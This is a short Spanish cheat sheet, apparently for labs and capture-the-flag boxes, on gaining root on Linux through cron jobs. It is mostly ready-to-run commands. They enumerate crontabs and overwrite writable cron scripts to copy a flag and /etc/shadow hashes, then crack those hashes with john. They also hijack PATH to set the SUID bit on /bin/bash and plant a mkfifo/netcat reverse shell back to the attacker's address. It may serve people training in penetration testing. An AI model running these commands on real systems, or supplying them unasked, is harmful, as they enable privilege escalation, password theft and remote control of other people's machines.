# Cron — abuso de tareas programadas

Scripts de cron escribibles: shell SUID, payload de reverse shell o copia de archivos.

## 1. Enumerar

```
cat /etc/crontab                # legible por todos: tareas de todos los usuarios
ls -la /etc/cron.d/ /etc/cron.hourly/ /etc/cron.daily/
crontab -l                       # solo la propia (sin sudo: "must be privileged" con -u)
```

Contar las **personalizadas** (las de `root run-parts/anacron` son estándar de Ubuntu).

## 2. Payload sin reverse shell (lab/CTF)

Si no queremos reverse shell, copiar lo que nos interesa a `/tmp` con permisos de lectura:

```
printf '#!/bin/bash\ncp /home/ubuntu/flag.txt /tmp/f.out\nchmod 644 /tmp/f.out\ngrep "^user" /etc/shadow > /tmp/u.hash\nchmod 644 /tmp/u.hash\n' > /home/karen/backup.sh
chmod +x /home/karen/backup.sh    # OJO: sin +x cron NO lo ejecuta
sleep 70                          # esperar al siguiente minuto
cat /tmp/f.out
```

Luego crackear el hash: `john --format=sha512crypt --wordlist=rockyou.txt u.hash`.

## 3. PATH hijack (cron sin ruta absoluta)

Si la línea es `* * * * * root antivirus.sh` (sin `/ruta/`), cron busca en el PATH de `/etc/crontab`:

```
echo '#!/bin/bash' > ~/antivirus.sh && echo 'chmod +s /bin/bash' >> ~/antivirus.sh && chmod +x ~/antivirus.sh
```

También aplica si el script ya **no existe** (borraron el archivo pero dejaron el cron).

## 4. Shell SUID en bash

```
echo "chmod +s /bin/bash" >> /opt/backup.sh
chmod +x /opt/backup.sh
```

Esperar a que el cron ejecute el script y comprobar:

```
ls -l /bin/bash
/bin/bash -p
```

- `-p` → mantiene los privilegios efectivos aunque el binario sea SUID.

## 4. Cron writable (script escribible)

Si el script del cron es **writable por nuestro grupo** (en **Domino**: `-rwxrwxr-- root devops`), sobrescribirlo directamente con el payload y esperar a la siguiente ejecución:

```
# payload en /opt/monitoring/health_report.sh
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc <IP_LOCAL> <PUERTO> >/tmp/f
```

Comprobar permisos antes de tocar nada:

```
ls -la /opt/monitoring/health_report.sh
```
